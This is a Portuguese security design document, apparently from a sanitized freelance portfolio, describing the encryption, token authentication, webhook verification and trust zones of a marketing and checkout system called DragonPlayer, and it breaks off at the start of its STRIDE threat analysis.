# Segurança da Informação, Arquitetura Defensiva & Política de Sigilo (NDA) — DragonPlayer

[![Classificação](https://img.shields.io/badge/Classifica%C3%A7%C3%A3o-Portf%C3%B3lio%20Sanitizado%20(NDA)-0F172A?style=for-the-badge)](../LICENSE-NDA.md)
[![Criptografia](https://img.shields.io/badge/Criptografia-AES--256--GCM%20%2B%20HMAC--SHA--256-1E40AF?style=for-the-badge)](#2-arquitetura-criptográfica--gestão-de-segredos)
[![Conformidade](https://img.shields.io/badge/Conformidade-OWASP%20Top%2010%20%7C%20ASVS%20L2%20%7C%20LGPD-047857?style=for-the-badge)](#5-conformidade-owasp-top-10-20212025--owasp-asvs-nível-2)
[![Threat Model](https://img.shields.io/badge/Threat%20Model-STRIDE%20Completo-B91C1C?style=for-the-badge)](#4-modelagem-de-ameaças-stride-completa)
[![Autor](https://img.shields.io/badge/Autor-Daniel%20Sobral-334155?style=for-the-badge)](../LICENSE-NDA.md)

---

## Sumário Executivo

Este documento apresenta a especificação completa de **Segurança da Informação, Arquitetura Defensiva, Conformidade LGPD e Governança de Sigilo (NDA)** do **DragonPlayer** — a ramificação estratégica de **Growth, Marketing, Captação de Leads, Funil de Vendas, Checkout (NixPay) e Automação Omnichannel de Campanhas** desenvolvida sob **Contrato Freelance com NDA** para a mesma empresa controladora do ecossistema **Dragon Play**.

Diferentemente de aplicações internas isoladas, o DragonPlayer opera na **fronteira pública de aquisição de clientes** e simultaneamente gerencia **credenciais sensíveis de integrações financeiras e de mensageria** (NixPay, WhatsApp Business Cloud API, Evolution API, Telegram Bot API e Webhooks HTTP), **bases massivas de leads** (lotes de 12.000+ registros), **fluxos de checkout transacional** e **instâncias persistentes de automação de navegador (`playwright-core`)**. Essa superfície de exposição mista — combinando tráfego não autenticado na borda com orquestração privilegiada no backend — exige uma postura de segurança **Defense-in-Depth**, orientada por **Zero Trust entre camadas** e desenhada desde a concepção (*Security by Design*).

### Objetivos deste Documento

1. **Transparência Técnica com Sigilo Contratual:** Demonstrar, em nível sênior de engenharia de segurança, as decisões arquiteturais, os controles criptográficos e as mitigações reais implementadas no DragonPlayer, preservando **100% de aderência ao NDA** (sem código-fonte proprietário, segredos, credenciais, PII ou endpoints internos).
2. **Rastreabilidade de Controles:** Mapear explicitamente cada risco de negócio e vetor técnico (STRIDE, OWASP Top 10, OWASP ASVS Nível 2, LGPD) aos módulos concretos da arquitetura (`crypto.ts`, `authMiddleware.ts`, `e2ee.ts`, `secureStorage.ts`, `securityGuard.ts`, `helmet` v9, `zod` v4, `node:sqlite`, `multer`, `playwright-core`, Docker).
3. **Prontidão Operacional:** Documentar playbooks de resposta a incidentes, auditoria forense (`HistoryTab` + alertas Telegram), matriz de testes negativos de segurança e checklists de revisão de código e hardening em produção.

### Índice Geral

1. [Política de Sigilo Freelance (NDA) & Proteção de Propriedade Intelectual](#1-política-de-sigilo-freelance-nda--proteção-de-propriedade-intelectual)
2. [Arquitetura Criptográfica & Gestão de Segredos](#2-arquitetura-criptográfica--gestão-de-segredos)
3. [Autenticação, Autorização & Controle de Acesso](#3-autenticação-autorização--controle-de-acesso)
4. [Modelagem de Ameaças STRIDE Completa](#4-modelagem-de-ameaças-stride-completa)
5. [Conformidade OWASP Top 10 (2021/2025) & OWASP ASVS Nível 2](#5-conformidade-owasp-top-10-20212025--owasp-asvs-nível-2)
6. [Segurança em Importação/Exportação de Dados, Privacidade & LGPD](#6-segurança-em-importaçãoexportação-de-dados-privacidade--lgpd)
7. [Isolamento de Instâncias `playwright-core` & Hardening de Infraestrutura Docker](#7-isolamento-de-instâncias-playwright-core--hardening-de-infraestrutura-docker)
8. [Rate Limiting, Proteção contra Abuso & Circuit Breaker Omnichannel](#8-rate-limiting-proteção-contra-abuso--circuit-breaker-omnichannel)
9. [Auditoria Forense, Playbook de Resposta a Incidentes & Matriz de Testes Negativos](#9-auditoria-forense-playbook-de-resposta-a-incidentes--matriz-de-testes-negativos)
10. [Checklists de Secure Code Review, Hardening em Produção & Governança Contínua](#10-checklists-de-secure-code-review-hardening-em-produção--governança-contínua)

---

## 1. Política de Sigilo Freelance (NDA) & Proteção de Propriedade Intelectual

### 1.1 Contexto Corporativo e Relação com o Ecossistema Dragon Play

O **DragonPlayer** não é um projeto acadêmico ou protótipo isolado: trata-se de um sistema de produção desenvolvido por **Daniel Sobral** sob **Contrato Freelance com Cláusula de Confidencialidade e Não Divulgação (NDA)** para a mesma organização responsável pelo produto **Dragon Play**. Enquanto o *Dragon Play* concentra a experiência principal do produto final, o **DragonPlayer** atua como a espinha dorsal comercial e de crescimento (*Growth Engine*), sendo responsável por:

- **Divulgação e Aquisição:** Landing pages de alta conversão, formulários instrumentados e webhooks de captação externa (`/api/webhooks/capture/:sourceId`).
- **Funil de Vendas e Monetização:** Jornada guiada de oferta, checkout integrado ao gateway **NixPay**, reconciliação automática via webhooks de pagamento e liberação de acesso na área do cliente (`UserDashboard`).
- **CRM Operacional e Automação Omnichannel:** Gestão de leads em escala (importação em lote de 12.000+ registros), segmentação, controle estrito de consentimento (Opt-in / Opt-out) e orquestração de campanhas via **Telegram**, **WhatsApp Business Cloud API**, **Evolution API**, **Webhooks HTTP** e automações isoladas com **`playwright-core`**.

Por operar diretamente sobre a receita, os canais de comunicação oficiais e a base de contatos da empresa contratante, a governança de propriedade intelectual e o sigilo técnico são tratados como requisitos de primeira classe.

### 1.2 Escopo Contratual do NDA e Proteção de Ativos

O contrato de confidencialidade abrange todo ativo técnico, comercial ou operacional produzido durante o ciclo de engenharia. A tabela abaixo define a classificação formal adotada para separar o que é **estritamente confidencial** do que pode ser documentado em nível arquitetural neste portfólio:

| Categoria de Ativo | Nível TLP / Sigilo | Política de Exposição neste Repositório | Justificativa de Segurança e Contratual |
| :--- | :--- | :--- | :--- |
| **Código-fonte proprietário** (`.ts`, `.tsx`, scripts SQL, Dockerfiles reais) | `TLP:RED` (Restrito) | **Zero exposição** (nenhum trecho real copiado) | Titularidade exclusiva da empresa contratante sob NDA e Lei nº 9.609/1998. |
| **Credenciais, tokens e chaves** (`server/data/.secrets.json`, API keys) | `TLP:RED` (Crítico) | **Zero exposição** (apenas nomes simbólicos/placeholders) | Prevenção absoluta contra comprometimento de contas NixPay, Meta, Telegram e infraestrutura. |
| **Dados pessoais de leads e clientes** (nomes, telefones, e-mails, transações) | `TLP:RED` (PII / LGPD) | **Zero exposição** (100% dados sintéticos em exemplos) | Conformidade legal obrigatória com a LGPD (Lei nº 13.709/2018) e sigilo comercial. |
| **Endpoints privados, IPs, domínios de produção e métricas financeiras reais** | `TLP:AMBER` (Confidencial) | **Redatado / abstraído** (rotas genéricas de arquitetura) | Redução de superfície de reconhecimento (*reconnaissance*) e sigilo estratégico. |
| **Regras de negócio proprietárias de precificação e copy comercial** | `TLP:AMBER` (Confidencial) | **Omitido** (foco estrito em engenharia e segurança) | Proteção de vantagem competitiva e segredo industrial do contratante. |
| **Decisões arquiteturais, padrões criptográficos e controles defensivos** | `TLP:CLEAR` (Sanitizado) | **Documentado em profundidade** | Demonstração legítima de competência de engenharia sem comprometer segredos. |

### 1.3 Metodologia de Sanitização Documental

Antes da publicação de qualquer artefato neste repositório de portfólio, aplica-se um fluxo determinístico de **Sanitização em 5 Estágios** (*Sanitization Gate*), garantindo que nenhuma informação protegida vaze acidentalmente em textos, diagramas, tabelas ou metadados:

```mermaid
flowchart LR
    A["Conhecimento Arquitetural\n(Sessão de Engenharia)"] --> B["Estágio 1: Triagem NDA\n(Classificação TLP)"]
    B --> C{"Contém Código,\nSegredo ou PII?"}
    C -- "Sim" --> D["Estágio 2: Redação & Abstração\n(Substituição por Contratos Conceituais)"]
    C -- "Não" --> E["Estágio 3: Modelagem Técnica\n(Diagramas, Matrizes, Fluxos)"]
    D --> E
    E --> F["Estágio 4: Auditoria Anti-Vazamento\n(Varredura de Tokens, URLs, CPFs, IPs)"]
    F --> G{"Zero Ocorrências\nSensíveis?"}
    G -- "Não" --> D
    G -- "Sim" --> H["Estágio 5: Publicação Sanitizada\n(Portfólio Técnico + LICENSE-NDA.md)"]
```

#### Regras Inegociáveis da Sanitização

1. **Pseudocódigo apenas conceitual (quando necessário):** Qualquer representação estrutural de envelope criptográfico, payload de webhook ou esquema de validação usa estritamente formatos abstratos e valores fictícios (`<REDACTED>`, `example.invalid`, `00000000-0000-0000-0000-000000000000`).
2. **Proibição de telemetria real:** Nenhuma captura de tela de bancos de dados reais, logs de produção, métricas de faturamento ou relatórios exportados é incluída.
3. **Alinhamento com `LICENSE-NDA.md`:** Toda a documentação referencia explicitamente os termos de propriedade intelectual e limitações de uso descritos em [LICENSE-NDA.md](../LICENSE-NDA.md).
4. **Rastreabilidade de Autoria:** A autoria técnica de **Daniel Sobral** é declarada de forma transparente, distinguindo o trabalho de engenharia realizado da propriedade legal do software em produção.

---

## 2. Arquitetura Criptográfica & Gestão de Segredos

O DragonPlayer atua como cofre operacional para integrações externas de alto impacto financeiro e reputacional. Um vazamento do banco de dados SQLite ou de backups de disco não pode, em hipótese alguma, expor em texto claro tokens de bots, chaves da API do WhatsApp, credenciais do gateway NixPay ou cookies de sessão de navegadores automatizados. Para atingir essa garantia, a arquitetura implementa **criptografia autenticada em repouso no servidor** combinada com **camadas defensivas no cliente**.

### 2.1 Criptografia Autenticada no Servidor (`server/security/crypto.ts`)

O módulo central `server/security/crypto.ts` implementa **AES-256-GCM** (*Advanced Encryption Standard* com chave de 256 bits em modo *Galois/Counter Mode*) utilizando exclusivamente a biblioteca nativa `node:crypto` (OpenSSL auditado do runtime Node.js), evitando dependências criptográficas de terceiros não auditadas.

#### Por que AES-256-GCM (AEAD)?

A escolha do modo **GCM** (*Authenticated Encryption with Associated Data*) sobre modos clássicos como CBC ou CTR elimina classes inteiras de vulnerabilidades:

- **Confidencialidade + Integridade + Autenticidade simultâneas:** Cada cifragem produz uma *Authentication Tag* (`authTag`) de 128 bits (16 bytes). Qualquer adulteração de um único bit no texto cifrado, no IV ou nos dados associados invalida matematicamente a decifragem antes que qualquer byte de texto claro seja retornado à aplicação.
- **Imunidade a Padding Oracle Attacks:** Por ser um modo baseado em contador (sem padding PKCS#7), ataques clássicos de oráculo de preenchimento (como POODLE/Lucky13 em CBC) não se aplicam.
- **Desempenho acelerado por hardware:** Aproveita instruções AES-NI e PCLMULQDQ disponíveis em CPUs modernas, permitindo cifrar e decifrar snapshots de sessão e credenciais com latência sub-milissegundo.

#### Inventário de Ativos Protegidos por `server/security/crypto.ts`

| Ativo Sensível | Local de Armazenamento | Proteção Aplicada | Impacto se Exposto em Texto Claro |
| :--- | :--- | :--- | :--- |
| **Telegram Bot Token** | `node:sqlite` (tabela de canais/configurações) | AES-256-GCM + IV único + `authTag` | Sequestro do bot oficial, spam em massa, vazamento de alertas operacionais. |
| **WhatsApp Business Cloud API Access Token** | `node:sqlite` | AES-256-GCM + IV único + `authTag` | Disparo não autorizado em nome da marca, banimento da conta Meta/WABA. |
| **Evolution API Key** | `node:sqlite` | AES-256-GCM + IV único + `authTag` | Controle total das instâncias WhatsApp conectadas e leitura de mensagens. |
| **Chaves de API e Segredo de Webhook NixPay** | `node:sqlite` | AES-256-GCM + IV único + `authTag` | Fraude em checkout, falsificação de confirmações de pagamento, consulta de transações. |
| **Bearer Tokens / Headers de Webhooks HTTP** | `node:sqlite` | AES-256-GCM + IV único + `authTag` | Movimentação lateral para sistemas terceiros integrados via webhook. |
| **Snapshots de Sessão `playwright-core`** | Volume isolado / registros de instância | AES-256-GCM + IV único + `authTag` | Sequestro de sessão autenticada (*Session Hijacking*) sem necessidade de credenciais. |

#### Anatomia do Envelope Criptográfico

Cada segredo cifrado é serializado em um envelope versionado e autodescritivo, garantindo interoperabilidade futura para rotação de algoritmos ou chaves:

```text
Formato do Envelope Cifrado (Armazenado em Repouso):
┌─────────┬──────────────┬─────────────────┬──────────────────────────┐
│ Versão  │  IV (Nonce)  │    AuthTag      │       Ciphertext         │
│  "v1"   │ 12 bytes B64 │  16 bytes B64   │   N bytes B64 (Payload)  │
└─────────┴──────────────┴─────────────────┴──────────────────────────┘
Separador determinístico:  v1:<iv_base64>:<authTag_base64>:<ciphertext_base64>
```

#### Garantias de Implementação do Módulo Criptográfico

1. **IV Estritamente Único por Operação:** A cada chamada de cifragem — inclusive ao atualizar o mesmo segredo — um novo *Initialization Vector* de **96 bits (12 bytes)** é gerado via `crypto.randomBytes(12)` (CSPRNG do sistema operacional). A reutilização de IV sob a mesma chave em GCM destruiria a confidencialidade e a autenticidade do stream; portanto, o IV jamais é estático, sequencial ou derivado deterministicamente do texto claro.
2. **Verificação Obrigatória de `authTag`:** Durante a decifragem, o decifrador valida rigorosamente a tag de autenticação de 16 bytes via `decipher.setAuthTag(authTag)` antes de invocar `decipher.final()`. Falhas de integridade lançam exceção controlada de segurança, registrando evento de auditoria sem vazar detalhes do erro criptográfico ao cliente HTTP.
3. **Separação de Chaves por Contexto (Key Separation):** O sistema mantém segredos distintos para cifragem em repouso (chave mestra AES-256 de 32 bytes) e assinatura de tokens administrativos (segredo HMAC-SHA-256), evitando reutilização criptográfica entre primitivas distintas.
4. **Higienização de Logs:** Credenciais decifradas existem apenas em memória volátil durante o escopo mínimo da requisição de saída (ex.: chamada HTTPS para a Meta Graph API ou NixPay) e nunca são serializadas em `console.log`, respostas de erro HTTP ou entradas da `HistoryTab`.

### 2.2 Gestão de Chaves Mestras em Volume Isolado (`server/data/.secrets.json`)

A segurança da criptografia simétrica depende integralmente da proteção da chave mestra (*Key Encryption Key / Master Key*). No DragonPlayer, essa gestão segue o princípio de **isolamento físico e lógico fora de qualquer raiz servida publicamente**:

- **Localização Isolada:** As chaves mestras residem exclusivamente em `server/data/.secrets.json`, montado em volume persistente dedicado fora dos diretórios `public/`, `dist/` ou rotas estáticas do Express. O servidor web nunca mapeia `server/data/` para servir arquivos.
- **Permissões Restritas no Sistema de Arquivos:** O arquivo `.secrets.json` é provisionado com permissão restritiva (`0600` — leitura e escrita apenas pelo usuário não-root proprietário do processo Node.js) e o diretório `server/data/` com permissão `0700`.
- **Bootstrap Seguro (Zero Hardcoded Secrets):** Caso o ambiente seja inicializado pela primeira vez sem chave pré-injetada via variáveis de ambiente de produção, o bootstrap gera chaves criptograficamente fortes via CSPRNG (`32 bytes` de entropia real por chave) e persiste atomicamente em `server/data/.secrets.json`. Nenhuma chave padrão, fallback previsível ou segredo *hardcoded* existe no código-fonte.
- **Exclusão de Controle de Versão e Backups Mistos:** `.gitignore` e `.dockerignore` bloqueiam explicitamente `server/data/`, `*.secrets.json`, `*.sqlite*` e diretórios de instâncias, impedindo commits acidentais ou empacotamento indevido na imagem Docker.
- **Suporte a Rotação de Chaves:** O prefixo de versão no envelope (`v1:...`) permite introduzir novas chaves mestras (`v2:...`) e executar re-cifragem em lote (*key rotation job*) sem downtime destrutivo e sem expor credenciais em disco durante a migração.

### 2.3 Ciclo Criptográfico Completo (Diagrama de Sequência)

```mermaid
sequenceDiagram
    autonumber
    participant Admin as AdminPanel (Browser)
    participant API as Express API + authMiddleware
    participant Crypto as server/security/crypto.ts
    participant KeyStore as server/data/.secrets.json
    participant DB as node:sqlite (Volume Isolado)

    Note over Admin,DB: Fluxo 1 — Armazenamento Seguro de Credencial de Integração (ex.: NixPay / WhatsApp)
    Admin->>API: POST /api/integrations (HTTPS + Token HMAC Admin)
    API->>API: Valida HMAC (timingSafeEqual) + Schema Zod v4
    API->>Crypto: encryptSecret(plainCredential)
    Crypto->>KeyStore: Carrega Master Key (256-bit em memória segura)
    Crypto->>Crypto: Gera IV único (12 bytes CSPRNG)
    Crypto->>Crypto: Executa AES-256-GCM → ciphertext + authTag (16 bytes)
    Crypto-->>API: Envelope "v1:<iv>:<authTag>:<ciphertext>"
    API->>DB: INSERT/UPDATE parametrizado (apenas envelope cifrado)
    API-->>Admin: 200 OK (retorna apenas metadados mascarados, ex.: "****8f2a")

    Note over Admin,DB: Fluxo 2 — Uso Operacional durante Disparo de Campanha ou Validação
    API->>DB: SELECT envelope cifrado do canal ativo
    DB-->>API: "v1:<iv>:<authTag>:<ciphertext>"
    API->>Crypto: decryptSecret(envelope)
    Crypto->>Crypto: Valida formato, carrega Master Key e verifica authTag
    alt AuthTag inválida ou envelope adulterado
        Crypto-->>API: Lança IntegrityError (Auditoria + Alerta Telegram)
        API-->>Admin: Aborta operação com falha segura (fail-closed)
    else AuthTag válida
        Crypto-->>API: Credencial em memória volátil (escopo efêmero)
        API->>API: Realiza chamada HTTPS TLS 1.2+ ao provedor externo
    end
```

### 2.4 Proteção Client-Side (`src/security/e2ee.ts`, `secureStorage.ts`, `securityGuard.ts`)

Embora a fronteira de segurança definitiva resida sempre no servidor (*never trust the client*), o frontend do DragonPlayer opera com sessões administrativas, visualizações de leads e dados operacionais no navegador. Para reduzir drasticamente a superfície de exposição client-side — especialmente contra inspeção trivial, extensões maliciosas de baixa sofisticação, persistência acidental de dados sensíveis no disco do usuário e ataques de manipulação de DOM — a arquitetura inclui três módulos dedicados em `src/security/`:

#### 1. `src/security/e2ee.ts` (Proteção Criptográfica de Transporte e Payloads no Cliente)
- Emprega a **Web Crypto API** nativa do navegador (`window.crypto.subtle`), evitando bibliotecas JS puras vulneráveis a ataques de canal lateral ou entropia fraca.
- Fornece primitivas de derivação e cifragem simétrica autenticada para encapsular payloads sensíveis antes de persistência efêmera ou tráfego complementar, atuando como camada adicional (*defense-in-depth*) sobre o TLS 1.3.
- Garante geração de nonces únicos via `window.crypto.getRandomValues`.

#### 2. `src/security/secureStorage.ts` (Armazenamento Local Blindado no Navegador)
- Encapsula o acesso a `localStorage` e `sessionStorage`, proibindo o armazenamento de estado sensível em texto claro no navegador.
- Aplica ofuscação/cifragem de valores com chaves derivadas de sessão e controle de integridade na leitura: caso um item armazenado seja corrompido ou adulterado manualmente via DevTools, o módulo descarta o valor de forma segura (*fail-safe*) e força reautenticação limpa.
- Implementa **expiração lógica (TTL)** no lado do cliente e limpeza automática (*wipe*) no evento de logout ou revogação de sessão (`401 Unauthorized`).

#### 3. `src/security/securityGuard.ts` (Guarda de Integridade e Redução de Superfície no Runtime)
- Centraliza políticas defensivas de runtime no SPA: verificação de contexto seguro (`window.isSecureContext` em produção), proteção contra clickjacking complementar ao cabeçalho `X-Frame-Options` / `frame-ancestors` (detecção de enquadramento indevido em `iframe`), e sanitização defensiva de fluxos de navegação.
- Reduz exposição acidental de estado interno em produção (supressão de logs verbosos de depuração no console do navegador e validação de integridade de contexto da sessão ativa).

> [!IMPORTANT]
> **Princípio Arquitetural:** Os módulos client-side (`e2ee.ts`, `secureStorage.ts`, `securityGuard.ts`) são tratados estritamente como **controles complementares de redução de superfície**. Nenhuma decisão de autorização, validação de pagamento NixPay, regra de Opt-out LGPD ou proteção de segredo de integração depende exclusivamente do navegador — todas são impostas autoritativamente no backend.

---

## 3. Autenticação, Autorização & Controle de Acesso (`server/security/authMiddleware.ts`)

O DragonPlayer atende simultaneamente três públicos com níveis de confiança diametralmente opostos: **visitantes anônimos** na internet pública (Landing Page, Funil de Vendas e Checkout), **clientes finais** (`UserDashboard`) e **operadores administrativos** (`AdminPanel`) com poder de disparo omnichannel em massa e gerenciamento de integrações financeiras. O módulo `server/security/authMiddleware.ts` atua como o ponto central de aplicação de políticas (*Policy Enforcement Point — PEP*), garantindo isolamento rigoroso entre esses domínios.

### 3.1 Tokens Administrativos Assinados com HMAC-SHA-256

Em vez de adotar bibliotecas pesadas sujeitas a vulnerabilidades históricas de confusão de algoritmo (`alg: none`, troca de RS256 para HS256), o DragonPlayer utiliza uma implementação enxuta, determinística e auditável de **tokens administrativos assinados com HMAC-SHA-256** sobre `node:crypto`:

#### Estrutura e Ciclo de Vida do Token Administrativo

```text
Token Administrativo (Stateless + Revogável):
<payload_base64url>.<assinatura_hmac_sha256_base64url>

Payload Estruturado (Claims Mínimas):
- sub : identificador do operador autenticado
- role: escopo explícito (ex.: "admin")
- jti : UUID v4 único por sessão (usado para revogação explícita e auditoria)
- iat : timestamp UNIX de emissão (issued at)
- exp : timestamp UNIX de expiração estrita (TTL curto configurável)
```

#### Garantias de Verificação Criptográfica em `authMiddleware.ts`

1. **Comparação em Tempo Constante (`crypto.timingSafeEqual`):** A assinatura recebida é comparada com a assinatura esperada utilizando exclusivamente `crypto.timingSafeEqual` sobre buffers de tamanho validado. Isso elimina completamente ataques de canal lateral por tempo (*Timing Attacks*), impedindo que um atacante deduza a assinatura byte a byte medindo variações de microssegundos na resposta HTTP.
2. **Validação Estrita de Expiração (`exp`) e Janela de Emissão (`iat`):** Tokens expirados ou emitidos no futuro (além de uma margem mínima de *clock skew*) são rejeitados imediatamente com `401 Unauthorized`, sem fornecer detalhes internos sobre o motivo exato da recusa.
3. **Revogação Imediata (Blacklist / Token Version):** Mesmo sendo tokens assinados, o middleware suporta revogação imediata por `jti` (logout explícito, bloqueio de emergência ou suspeita de comprometimento) e invalidação global por rotação do segredo HMAC em `server/data/.secrets.json`.
4. **Rejeição de Algoritmo Implícito:** O servidor **não** confia em nenhum cabeçalho de algoritmo enviado pelo cliente — o algoritmo `sha256` é fixado no servidor, tornando ataques de *algorithm confusion* estruturalmente impossíveis.
5. **Política *Fail-Closed*:** Qualquer exceção durante o parsing, decodificação Base64URL ou verificação da assinatura resulta automaticamente em negação de acesso (`401`/`403`).

### 3.2 Isolamento Estrito de Domínios Funcionais (Trust Zones & RBAC)

Cada rota da API Express é vinculada explicitamente a uma zona de confiança. Não existem rotas administrativas protegidas apenas por "ocultação de URL" no frontend (*Security by Obscurity* é terminantemente rejeitada).

| Zona de Confiança | Superfície / Módulo | Mecanismo de Autenticação | Escopo de Dados Permitido | Proteções Adicionais |
| :--- | :--- | :--- | :--- | :--- |
| **Zona 0 — Pública** | Landing Page, Funil de Vendas, Checkout NixPay, Opt-out público | Nenhum (tráfego anônimo) | Apenas ativos públicos, criação de lead (write-only), criação de intenção de checkout e descadastramento de titular | Rate Limiting por IP, `zod` v4 estrito, CSP/Helmet v9, sem exposição de listagens ou IDs sequenciais previsíveis |
| **Zona 1 — Cliente (`UserDashboard`)** | Área autenticada do comprador pós-checkout | Sessão vinculada exclusivamente ao registro de compra/cliente validado | Somente o próprio status de pedido, acesso adquirido e histórico individual (proteção estrita contra **BOLA/IDOR**) | Escopo filtrado por `ownerId` em toda query SQLite; zero acesso a tabelas administrativas ou leads de terceiros |
| **Zona 2 — Integrações Externas (Webhooks)** | `/api/webhooks/capture/:sourceId` e Webhook de Pagamento **NixPay** | Token/Segredo por origem (`sourceId`) ou assinatura HMAC-SHA-256 do provedor NixPay | Apenas ingestão de lead vinculado à fonte autorizada ou transição de estado de pagamento correspondente | Validação de assinatura em tempo constante, janela anti-replay, idempotência transacional no SQLite |
| **Zona 3 — Administrativa (`AdminPanel`)** | Gestão de Leads, Campanhas, Canais, Instâncias `playwright-core`, `HistoryTab`, Configurações | Token Administrativo HMAC-SHA-256 (`authMiddleware.ts`) | Controle total de operações comerciais, disparo de campanhas e gestão de integrações (credenciais retornadas sempre mascaradas) | Rate limit rigoroso no login, lockout progressivo, auditoria integral na `HistoryTab` + alerta Telegram em ações críticas |

#### Defesa Contra BOLA / IDOR (Broken Object Level Authorization)

Em todas as rotas da `UserDashboard` e de gestão de recursos parametrizados (`/api/.../:id`), a autorização verifica **simultaneamente** a identidade autenticada e a propriedade do recurso no banco de dados. Um cliente autenticado nunca consegue visualizar ou alterar dados de outro cliente manipulando parâmetros de URL, corpo JSON ou query string.

### 3.3 Segurança de Webhooks de Captação & Webhooks de Pagamento NixPay

Webhooks representam endpoints públicos críticos que acionam efeitos colaterais de negócio (criação de leads em massa ou liberação automática de acesso pago). O DragonPlayer trata ambos com controles dedicados de autenticidade, integridade e idempotência.

#### A) Webhooks de Captação (`/api/webhooks/capture/:sourceId`)

- **Autenticação por Origem (`sourceId`):** Cada fonte de captação cadastrada (ex.: formulários externos, integrações de anúncios, parceiros) possui identificador próprio e segredo/token cifrado em repouso (AES-256-GCM). Requisições sem credencial válida para aquele `sourceId` específico são descartadas com `401 Unauthorized`.
- **Isolamento de Escopo:** Uma chave de captação concede estritamente permissão de **escrita de novos leads** na origem associada — jamais leitura da base existente, modificação de campanhas ou acesso administrativo.
- **Validação Schema-First (`zod` v4):** Campos extras desconhecidos são descartados (*strip*), tipos e tamanhos são rigidamente limitados (evitando *payload inflation* e *mass assignment*), e telefones/e-mails são normalizados antes da persistência.
- **Rate Limiting por Origem e por IP:** Evita que uma fonte externa mal configurada ou comprometida inunde o banco de dados ou dispare loops infinitos de automação.

#### B) Webhooks de Pagamento **NixPay** (Reconciliação Transacional)

O webhook do gateway **NixPay** é o gatilho autoritativo para confirmar pagamentos e liberar entregas/acessos. Confiança cega nesse endpoint permitiria a um atacante forjar pagamentos sem transferir fundos. Por isso, o fluxo aplica **quatro barreiras obrigatórias em sequência**:

1. **Verificação de Assinatura sobre o Raw Body:** O middleware preserva o `rawBody` (bytes exatos recebidos antes do parsing JSON) e recalcula o HMAC com o segredo de webhook NixPay (decifrado em memória via `crypto.ts`), comparando com o cabeçalho de assinatura via `crypto.timingSafeEqual`.
2. **Proteção contra Replay Attacks (Timestamp Tolerance):** O timestamp do evento enviado pelo gateway é validado contra uma janela estrita de tolerância (ex.: ±5 minutos). Requisições interceptadas e reenviadas fora dessa janela são rejeitadas automaticamente.
3. **Idempotência Transacional no `node:sqlite`:** O identificador único do evento/transação (`eventId` / `transactionId`) é registrado em tabela/índice com restrição `UNIQUE` dentro de uma transação atômica SQLite. Reentregas legítimas (retries de rede do NixPay) retornam `200 OK` de forma idempotente **sem duplicar** liberações de acesso, créditos ou disparos de boas-vindas.
4. **Validação de Transição de Estado (State Machine):** O backend verifica se a transição solicitada é válida (ex.: `pending` -> `paid`; `paid` -> `refunded`/`chargeback`). Eventos fora de ordem nunca regridem um estado terminal nem liberam acesso em transações canceladas ou reembolsadas.

### 3.4 Fluxo de Autenticação Administrativa e Validação de Webhook NixPay

```mermaid
sequenceDiagram
    autonumber
    participant Ext as Gateway NixPay
    participant Edge as Reverse Proxy (TLS 1.3)
    participant WH as Endpoint /api/webhooks/nixpay
    participant Crypto as crypto.ts (AES-256-GCM + HMAC)
    participant DB as node:sqlite (Transação Atômica)
    participant Audit as HistoryTab + Alerta Telegram

    Ext->>Edge: POST Webhook (rawBody + Signature + Timestamp)
    Edge->>WH: Encaminha requisição preservando rawBody
    WH->>WH: 1. Valida Timestamp (Janela Anti-Replay ±300s)
    alt Timestamp expirado
        WH->>Audit: Registra tentativa de replay suspeita
        WH-->>Ext: 401 Unauthorized
    else Timestamp válido
        WH->>Crypto: 2. Decifra segredo NixPay e calcula HMAC(rawBody)
        WH->>WH: 3. Compara assinatura com crypto.timingSafeEqual
        alt Assinatura inválida
            WH->>Audit: Alerta de segurança (Assinatura NixPay inválida)
            WH-->>Ext: 401 Unauthorized
        else Assinatura válida
            WH->>DB: 4. BEGIN TRANSACTION + INSERT OR IGNORE eventId (UNIQUE)
            alt Evento já processado (Retry)
                DB-->>WH: Conflito de idempotência detectado
                WH-->>Ext: 200 OK (Idempotente — zero efeito colateral)
            else Novo evento válido
                WH->>DB: 5. Valida transição de estado + Atualiza pedido/acesso
                DB-->>WH: COMMIT
                WH->>Audit: Registra reconciliação na HistoryTab
                WH-->>Ext: 200 OK (Processado)
            end
        end
    end
```

---

## 4. Modelagem de Ameaças STRIDE Completa

Para garantir que nenhum vetor de ataque crítico fique descoberto entre a camada web pública, o backend Node.js/SQLite, as automações `playwright-core` e os provedores externos, o DragonPlayer foi modelado sistematicamente segundo a metodologia **STRIDE** (*Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege*).

### 4.1 Diagrama de Fronteiras de Confiança (Trust Boundaries)

```mermaid
flowchart TD
    subgraph TB0["Fronteira 0: Internet Pública (Não Confiável)"]
        U1["Visitante / Lead\n(Landing Page & Funil)"]
        U2["Cliente Final\n(UserDashboard)"]
        U3["Operador Admin\n(AdminPanel)"]
        EXT_CAP["Fontes Externas de Captação"]
        EXT_PAY["Gateway NixPay"]
    end

    subgraph TB1["Fronteira 1: Borda TLS & Reverse Proxy"]
        PROXY["HTTPS TLS 1.3 + Headers de Borda\n+ Filtro de Tamanho de Corpo"]
    end

    subgraph TB2["Fronteira 2: Container Aplicação DragonPlayer (Non-Root)"]
        API["Express API\nhelmet v9 + CORS + Rate Limit + zod v4"]
        AUTH["authMiddleware.ts\nHMAC-SHA-256 + timingSafeEqual"]
        CRYPTO["crypto.ts\nAES-256-GCM (AEAD)"]
        CAMPAIGN["Orquestrador Omnichannel\nCircuit Breaker + Opt-out Guard"]
        IMPORT["Pipeline Import/Export\nmulter + CSV Formula Sanitizer"]
    end

    subgraph TB3["Fronteira 3: Persistência Isolada (server/data)"]
        SECRETS[(".secrets.json\nChaves Mestras 0600")]
        SQLITE[("node:sqlite\nQueries Parametrizadas")]
    end

    subgraph TB4["Fronteira 4: Isolamento de Browser (playwright-core)"]
        PW1["Instância 1\ninstances/<id1>/user-data"]
        PW2["Instância N\ninstances/<idN>/user-data"]
    end

    subgraph TB5["Fronteira 5: APIs Terceiras (Saída Controlada)"]
        TG["Telegram Bot API"]
        WA["WhatsApp Cloud / Evolution API"]
        WH_OUT["Webhooks HTTP\n(Proteção SSRF)"]
    end

    U1 & U2 & U3 & EXT_CAP & EXT_PAY --> PROXY
    PROXY --> API
    API --> AUTH
    AUTH --> CRYPTO & CAMPAIGN & IMPORT
    CRYPTO --> SECRETS
    API & CAMPAIGN & IMPORT --> SQLITE
    CAMPAIGN --> PW1 & PW2
    CAMPAIGN --> TG & WA & WH_OUT
```

### 4.2 Análise Detalhada por Categoria STRIDE

#### S — Spoofing (Falsificação de Identidade)
